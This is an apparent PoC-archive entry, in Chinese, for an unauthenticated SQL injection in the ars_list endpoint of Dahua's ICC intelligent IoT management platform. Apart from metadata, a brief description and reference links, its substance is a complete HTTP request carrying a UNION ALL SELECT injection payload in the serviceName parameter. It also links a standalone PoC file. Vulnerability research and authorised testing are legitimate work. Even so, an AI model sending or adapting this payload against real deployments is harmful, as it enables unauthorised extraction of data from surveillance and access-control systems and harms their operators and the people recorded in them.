---
title: 大华ICC智能物联综合管理平台 ars_list 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 大华
product: 大华ICC智能物联综合管理平台
published: '2025-12-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10505.html
biupoc_url: https://poc.biu.life/ti/yMmmxkI9JGOdeKX4ygGD6R57lwJp0xRNJSwjsoz61pgpMdVRlACC2izCxlRFWThqjJi7a7V1W3s1h_1RakCv4EwiZS06_TfyUnLld3CLoK3a0SM6vuxN1rbp6Az-zO8yIQ
references:
- https://www.cnblogs.com/Domren/articles/19473055
- https://www.ddpoc.com/DVB-2024-7176.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://cn-sec.com/archives/tag/%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
- https://cn-sec.com/archives/4900102.html
- https://www.ddpoc.com/DVB-2025-10505.html
---

# 大华ICC智能物联综合管理平台 ars_list 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yMmmxkI9JGOdeKX4ygGD6R57lwJp0xRNJSwjsoz61pgpMdVRlACC2izCxlRFWThqjJi7a7V1W3s1h_1RakCv4EwiZS06_TfyUnLld3CLoK3a0SM6vuxN1rbp6Az-zO8yIQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：大华ICC智能物联综合管理平台
- **收录日期**：2025-12-18
- **PoC 状态**：Public

## 描述

大华ICC智能物联综合管理平台 ars_list 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用此漏洞获取数据库中的信息。

## PoC

```http
GET /evo-apigw/evo-arsm/1.0.0/ars/list?serviceName='+UNION+ALL+SELECT+NULL,NULL,NULL,CONCAT(0x7e,md5('857732e0f6'),0x7e),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--+- HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_大华icc智能物联综合管理平台-ars-list-存在sql注入漏洞.http`](../../pocs/2025/2025_大华icc智能物联综合管理平台-ars-list-存在sql注入漏洞.http)


## 参考链接

- https://www.cnblogs.com/Domren/articles/19473055
- https://www.ddpoc.com/DVB-2024-7176.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://cn-sec.com/archives/tag/%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0
- https://cn-sec.com/archives/4900102.html
- https://www.ddpoc.com/DVB-2025-10505.html
